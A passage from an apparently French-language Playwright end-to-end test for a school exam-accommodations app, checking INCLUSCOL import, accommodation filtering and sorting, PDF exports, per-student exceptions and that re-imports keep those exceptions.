    await page.click('#incluscolZone [data-act="ok"]');
    assert.equal(await page.isHidden('#incluscolZone'), true);
    const res = await page.evaluate(() => ({
        a: DB.students.find(s => s.id === 'I1'), b: DB.students.find(s => s.id === 'I2'),
        nouveaux: DB.config.labels.filter(l => /^MH/.test(l.code)).map(l => l.code).sort(),
    }));
    assert.deepEqual(res.a.labels.sort(), ['DICT', 'MH665', 'TTEMPS']);
    assert.equal(res.a.tt, true);
    assert.deepEqual(res.b.labels.sort(), ['AESH', 'MH402', 'ORDI', 'SCRIPT']);
    assert.deepEqual(res.nouveaux, ['MH402', 'MH665']);
    assert.equal(JSON.stringify(res).includes('example.org'), false, 'mails non conservés');

    // Filtre par type et tri par type dans l'onglet Aménagements
    await page.evaluate(() => basculerFiltreAmen('TTEMPS'));
    assert.equal(await page.$$eval('#amenBody tr', t => t.length), 1);
    await page.evaluate(() => viderFiltreAmen());
    await page.selectOption('#amenTri', 'type');
    const groupes = await page.$$eval('#amenBody tr.amen-groupe th', t => t.map(x => x.textContent.split('—')[0].trim()));
    assert.ok(groupes.includes('TTEMPS') && groupes.includes('SCRIPT') && groupes.includes('MH665'), groupes.join(','));
    assert.ok(groupes.some(g => /^Sans aménagement/.test(g)));

    const [dl] = await Promise.all([page.waitForEvent('download'), page.evaluate(() => exportAmenagPDF('type'))]);
    assert.equal(dl.suggestedFilename(), 'Liste_Amenagements_type.pdf');
    const [fiches] = await Promise.all([page.waitForEvent('download'), page.evaluate(() => exportFichesAmenagementsPDF())]);
    assert.equal(fiches.suggestedFilename(), 'Amenagements_par_eleve.pdf');
    const detail = await page.evaluate(() => incluscolDetailEleve(DB.students.find(s => s.id === 'I1')).map(l => l.code + ':' + (l.prevoir ? 'P' : '-')));
    assert.deepEqual(detail, ['MH102:P', 'MH611:P', 'MH665:P']);

    // Exceptions : retirer un aménagement, en ajouter un autre, préciser le motif
    await page.selectOption('#amenTri', 'nom');
    await page.click('button[aria-label^="Détail des aménagements de FICTIF"]');
    await page.waitForSelector('.incluscol-editeur');
    await page.click('.incluscol-editeur button[aria-label="Retirer MH611"]');
    await page.selectOption('#incluscolAjout_I1', 'MH507');
    await page.click('.incluscol-editeur .incluscol-ajout button');
    await page.fill('#incluscolMotif_I1', 'Décision du chef de centre');
    await page.dispatchEvent('#incluscolMotif_I1', 'change');
    const exc = await page.evaluate(() => { const s = DB.students.find(x => x.id === 'I1'); return { labels: s.labels.slice().sort(), codes: s.incluscol.codes, motif: s.incluscol.motif }; });
    assert.deepEqual(exc.labels, ['MH507', 'MH665', 'TTEMPS']);
    assert.deepEqual(exc.codes, ['MH102', 'MH507', 'MH665']);
    assert.equal(exc.motif, 'Décision du chef de centre');
    assert.match(await page.textContent('.incluscol-editeur'), /Non retenus par l'établissement/);
    assert.match(await page.textContent('#amenBody'), /exception/);

    // Un nouvel import ne défait pas les exceptions
    await page.click('text=Importer INCLUSCOL');
    await page.setInputFiles('#incluscolFichier', fichier);
    await page.click('#incluscolZone [data-act="ok"]');
    const apres = await page.evaluate(() => DB.students.find(x => x.id === 'I1').labels.slice().sort());
    assert.deepEqual(apres, ['MH507', 'MH665', 'TTEMPS']);
    const [fiche] = await Promise.all([page.waitForEvent('download'), page.click('.incluscol-editeur button:has-text("Fiche PDF de cet élève")')]);
    assert.equal(fiche.suggestedFilename(), 'Amenagements_par_eleve.pdf');
    assert.deepEqual(erreurs, []);
    await ctx.close();
});
